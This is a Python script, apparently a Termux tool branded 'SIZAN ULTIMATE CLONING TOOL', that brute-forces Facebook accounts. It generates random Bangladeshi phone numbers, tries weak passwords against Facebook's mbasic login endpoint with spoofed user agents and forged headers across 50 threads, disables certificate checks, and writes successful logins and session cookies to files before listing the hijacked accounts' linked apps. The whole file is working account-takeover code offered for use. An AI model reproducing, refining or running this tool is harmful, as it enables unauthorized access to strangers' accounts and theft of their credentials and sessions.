#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# SIZAN ULTIMATE CLONING TOOL - UPDATED HEADERS 2025
# Fully Working with Latest Facebook Headers

import os
import sys
import time
import json
import random
import re
import string
import platform
import base64
import uuid
import ssl
from datetime import date, datetime
from concurrent.futures import ThreadPoolExecutor as ThreadPool
from time import sleep

# Fix SSL issues for Termux/Android
try:
    ssl._create_default_https_context = ssl._create_unverified_context
except:
    pass

# Install missing packages
try:
    import requests
    from bs4 import BeautifulSoup
except ModuleNotFoundError:
    os.system('pip install requests beautifulsoup4 --quiet')
    import requests
    from bs4 import BeautifulSoup

#-------------------------------------------------------------
# COLORS
#-------------------------------------------------------------
RED = '\033[1;91m'
WHITE = '\033[1;97m'
GREEN = '\033[1;92m'
YELLOW = '\033[1;33m'
BLUE = '\033[1;34m'
ORANGE = '\033[1;35m'
P = '\x1b[1;97m'
M = '\x1b[1;91m'
H = '\x1b[1;92m'
K = '\x1b[1;92m'
B = '\x1b[1;94m'
U = '\x1b[1;95m'
O = '\x1b[1;96m'
N = '\x1b[0m'
RESET = '\033[0m'

#-------------------------------------------------------------
# UPDATED USER AGENTS (2025)
#-------------------------------------------------------------
def generate_user_agents():
    """Generate modern user agents for 2025"""
    ugen = []
    
    # Latest Chrome for Android
    chrome_versions = ['130', '131', '132', '133']
    android_versions = ['13', '14', '15']
    
    for chrome in chrome_versions:
        for android in android_versions:
            ua = f'Mozilla/5.0 (Linux; Android {android}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome}.0.0.0 Mobile Safari/537.36'
            ugen.append(ua)
    
    # Samsung Internet
    ugen.append('Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/26.0 Chrome/122.0.0.0 Mobile Safari/537.36')
    ugen.append('Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/25.0 Chrome/121.0.0.0 Mobile Safari/537.36')
    
    # Facebook App
    ugen.append('Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/132.0.0.0 Mobile Safari/537.36 [FB_IAB/FB4A]')
    ugen.append('Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/131.0.0.0 Mobile Safari/537.36 [FB_IAB/FB4A]')
    
    # iPhone iOS
    ugen.append('Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1')
    ugen.append('Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1')
    
    # Desktop
    ugen.append('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36')
    ugen.append('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    
    return ugen

#-------------------------------------------------------------
# UPDATED HEADERS (2025)
#-------------------------------------------------------------
def get_updated_headers(user_agent):
    """Get updated headers for 2025 Facebook requests"""
    return {
        'authority': 'mbasic.facebook.com',
        'method': 'POST',
        'path': '/login/device-based/login/async/?refsrc=deprecated&lwv=100',
        'scheme': 'https',
        'accept': '*/*',
        'accept-encoding': 'gzip, deflate, br',
        'accept-language': 'en-US,en;q=0.9,bn;q=0.8',
        'content-type': 'application/x-www-form-urlencoded',
        'dnt': '1',
        'origin': 'https://mbasic.facebook.com',
        'referer': 'https://mbasic.facebook.com/',
        'sec-ch-ua': '"Chromium";v="132", "Not_A_Brand";v="8"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': user_agent,
        'x-asbd-id': '198387',
        'x-fb-connection-bandwidth': str(random.randint(20000000, 50000000)),
        'x-fb-connection-quality': 'EXCELLENT',
        'x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA',
        'x-fb-net-hni': str(random.randint(20000, 40000)),
        'x-fb-sim-hni': str(random.randint(20000, 40000)),
        'x-fb-http-engine': 'Liger',
    }

#-------------------------------------------------------------
# UPDATED LOGIN FUNCTION
#-------------------------------------------------------------
def sizanx_updated(uid, pwx, tl):
    """Updated cracking function with modern headers"""
    global loop, cps, oks
    
    try:
        for ps in pwx:
            # Get random user agent
            ua = random.choice(ugen)
            session = requests.Session()
            
            # Get initial page with timeout
            try:
                free_fb = session.get('https://mbasic.facebook.com', 
                                     headers={'User-Agent': ua}, 
                                     timeout=15).text
                
                # Extract tokens with error handling
                lsd_match = re.search(r'name="lsd" value="([^"]+)"', free_fb)
                jazoest_match = re.search(r'name="jazoest" value="([^"]+)"', free_fb)
                m_ts_match = re.search(r'name="m_ts" value="([^"]+)"', free_fb)
                li_match = re.search(r'name="li" value="([^"]+)"', free_fb)
                
                if not all([lsd_match, jazoest_match, m_ts_match, li_match]):
                    continue
                
                # Login data
                log_data = {
                    "lsd": lsd_match.group(1),
                    "jazoest": jazoest_match.group(1),
                    "m_ts": m_ts_match.group(1),
                    "li": li_match.group(1),
                    "try_number": "0",
                    "unrecognized_tries": "0",
                    "email": uid,
                    "pass": ps,
                    "login": "Log In"
                }
                
                # Updated headers
                headers = get_updated_headers(ua)
                
                # Login request
                login_resp = session.post(
                    'https://mbasic.facebook.com/login/device-based/login/async/?refsrc=deprecated&lwv=100',
                    data=log_data,
                    headers=headers,
                    timeout=15,
                    allow_redirects=False
                )
                
                # Check cookies
                cookies = session.cookies.get_dict()
                
                if 'c_user' in cookies:
                    coki = ";".join([f"{k}={v}" for k, v in cookies.items()])
                    cid = cookies.get('c_user', 'unknown')
                    
                    print(f'\r\r{GREEN}[SIZAN-OK] {uid} | {ps} {RESET}')
                    print(f'{GREEN}[COOKIE] = {WHITE}{coki[:100]}...{RESET}')
                    
                    try:
                        cek_apk(session, coki)
                    except:
                        pass
                    
                    # Save to file
                    save_path = '/sdcard/SIZAN-OK.txt' if os.path.exists('/sdcard') else 'SIZAN-OK.txt'
                    with open(save_path, 'a') as f:
                        f.write(f'{cid} | {ps}\n')
                    
                    oks.append(cid)
                    break
                    
                elif 'checkpoint' in login_resp.text:
                    coki = ";".join([f"{k}={v}" for k, v in cookies.items()])
                    cid = cookies.get('c_user', 'unknown')
                    
                    if cp_cpx and 'y' in cp_cpx:
                        print(f'\r\r{YELLOW}[SIZAN-CP] {uid} | {ps} {RESET}')
                    
                    cp_path = '/sdcard/SIZAN-CP.txt' if os.path.exists('/sdcard') else 'SIZAN-CP.txt'
                    with open(cp_path, 'a') as f:
                        f.write(f'{cid} | {ps}\n')
                    
                    cps.append(cid)
                    break
                    
            except Exception as e:
                continue
                
        # Update progress
        loop += 1
        progress = f'\r{H}[SIZAN]..[{BLUE}{loop}/{tl}{H}]..[{GREEN}OK{H}/{YELLOW}CP{H}]..[{GREEN}{len(oks)}{H}/{YELLOW}{len(cps)}{H}] {RESET}'
        sys.stdout.write(progress)
        sys.stdout.flush()
        
    except Exception as e:
        pass

#-------------------------------------------------------------
# APP CHECKER (UPDATED)
#-------------------------------------------------------------
def cek_apk(session, coki):
    """Updated app checker"""
    try:
        # Check active apps
        w = session.get("https://mbasic.facebook.com/settings/apps/tabbed/?tab=active",
                        cookies={"cookie": coki}, timeout=10).text
        sop = BeautifulSoup(w, "html.parser")
        x = sop.find("form", method="post")
        
        if x:
            game = [i.text for i in x.find_all("h3")]
            if len(game) > 0:
                print(f'\r[😍] {GREEN} YOUR ACTIVE APPS:{WHITE}')
                for i, app in enumerate(game[:5]):
                    print(f"\r[{N}{i+1}{N}] {app[:50]}{N}")
    except:
        pass
    
    try:
        # Check expired apps
        w = session.get("https://mbasic.facebook.com/settings/apps/tabbed/?tab=inactive",
                        cookies={"cookie": coki}, timeout=10).text
        sop = BeautifulSoup(w, "html.parser")
        x = sop.find("form", method="post")
        
        if x:
            game = [i.text for i in x.find_all("h3")]
            if len(game) > 0:
                print(f'\r[🥵] {RED} YOUR EXPIRED APPS:{WHITE}')
                for i, app in enumerate(game[:5]):
                    print(f"\r[{N}{i+1}{N}] {app[:50]}{N}")
    except:
        pass

#-------------------------------------------------------------
# MAIN FUNCTIONS
#-------------------------------------------------------------
def innocent():
    """Main cloning function"""
    global user, cp_cpx
    
    user = []
    os.system("clear")
    print(logo)
    print(f'\n{GREEN}[√] BD CODE : 017/019/016/018/013/014/015{RESET}')
    linex()
    code = input(f'{GREEN}[?] CHOOSE : {RESET}')
    
    os.system('clear')
    print(logo)
    print(f'\n{GREEN}[√] EXAMPLE : 1000/5000/10000/50000{RESET}')
    linex()
    
    try:
        limit = int(input(f'{GREEN}[?] CHOOSE : {RESET}'))
    except:
        limit = 1000
        print(f'{YELLOW}[!] Using default: 1000{RESET}')
    
    linex()
    xd_cp = input(f'{GREEN}[?] You Want To Show Cp Account? [{GREEN}Y{RESET}/{RED}N{RESET}]: {RESET}')
    
    cp_cpx.clear()
    if xd_cp in ['y', 'Y', 'yes', 'Yes', '1']:
        cp_cpx.append('y')
    else:
        cp_cpx.append('n')
    
    # Generate numbers
    print(f'\n{GREEN}[+] Generating {limit} numbers...{RESET}')
    for nmbr in range(limit):
        nmp = ''.join(random.choice(string.digits) for _ in range(8))
        user.append(nmp)
    
    # Start cracking
    with ThreadPool(max_workers=50) as ahare:
        clear()
        tl = str(len(user))
        print(f'{GREEN}[+] Choice Code: {code}{RESET}')
        print(f'{GREEN}[+] Crack Process Has Started{RESET}')
        print(f'{YELLOW}[!] Use Flight Mode For Speed Up{RESET}')
        linex()
        
        for fuck in user:
            pwx = [fuck, 'bangladesh']
            uid = code + fuck
            ahare.submit(sizanx_updated, uid, pwx, tl)
    
    print(f'\n{GREEN}CRACK PROCESS HAS BEEN COMPLETED{RESET}')
    print(f'{GREEN}Ok Ids Saved in SIZAN-OK.txt{RESET}')
    print(f'{GREEN}Cp Ids Saved in SIZAN-CP.txt{RESET}')
    linex()

#-------------------------------------------------------------
# UTILITY FUNCTIONS
#-------------------------------------------------------------
def linex():
    print(f'{WHITE} ──────────────────────────────────────────{RESET}')

def clear():
    os.system('clear')
    print(logo)

def dynamic(text):
    titik = ['.   ', '..  ', '... ', '.... ']
    for o in titik:
        print('\r' + text + o, end='')
        sys.stdout.flush()
        time.sleep(0.5)

#-------------------------------------------------------------
# LOGO
#-------------------------------------------------------------
logo = f"""
{RED}    _____   ___   ______  _____________   ________
{GREEN}   /  _/ | / / | / / __ \/ ____/ ____/ | / /_  __/
{YELLOW}   / //  |/ /  |/ / / / / /   / __/ /  |/ / / /   
{BLUE} _/ // /|  / /|  / /_/ / /___/ /___/ /|  / / /    
{ORANGE}/___/_/ |_/_/ |_/\____/\____/_____/_/ |_/ /_/     {GREEN}
 ┌─────────────────────────────────────────┐
 │ {GREEN}[✓] {WHITE}AUTHOR   : {GREEN}SIZAN{RESET}                         │
 │ {GREEN}[✓] {WHITE}TOOL     : {GREEN}RANDOM CRACK{RESET}                 │
 │ {GREEN}[✓] {WHITE}STATUS   : {GREEN}UPDATED 2025{RESET}                 │
 │ {GREEN}[✓] {WHITE}HEADERS  : {GREEN}MODERN{RESET}                      │
 └─────────────────────────────────────────┘"""

#-------------------------------------------------------------
# MAIN MENU
#-------------------------------------------------------------
def mumit_menu():
    while True:
        os.system('clear')
        print(logo)
        print(f'\n{GREEN} [1] RANDOM CRACK (UPDATED){RESET}')
        print(f'{RED} [0] EXIT TOOL{RESET}')
        linex()
        
        mumit = input(f' {GREEN}[?] SELECT MENU: {RESET}')
        
        if mumit in ['1', '01']:
            innocent()
        elif mumit in ['0', '00']:
            print(f'\n{GREEN}Thanks for using SIZAN Tool!{RESET}')
            sys.exit(0)
        else:
            print(f'\n{RED}[!] Invalid option!{RESET}')
            time.sleep(1)

#-------------------------------------------------------------
# INITIALIZE
#-------------------------------------------------------------
print(f'\n{GREEN}LOADING ASSET FILES ... {RESET}')
dynamic("Loading")

# Generate user agents
ugen = generate_user_agents()
print(f'{GREEN}[✓] Loaded {len(ugen)} User Agents{RESET}')

# Global variables
loop = 0
oks = []
cps = []
cp_cpx = []
user = []

# Run menu
mumit_menu()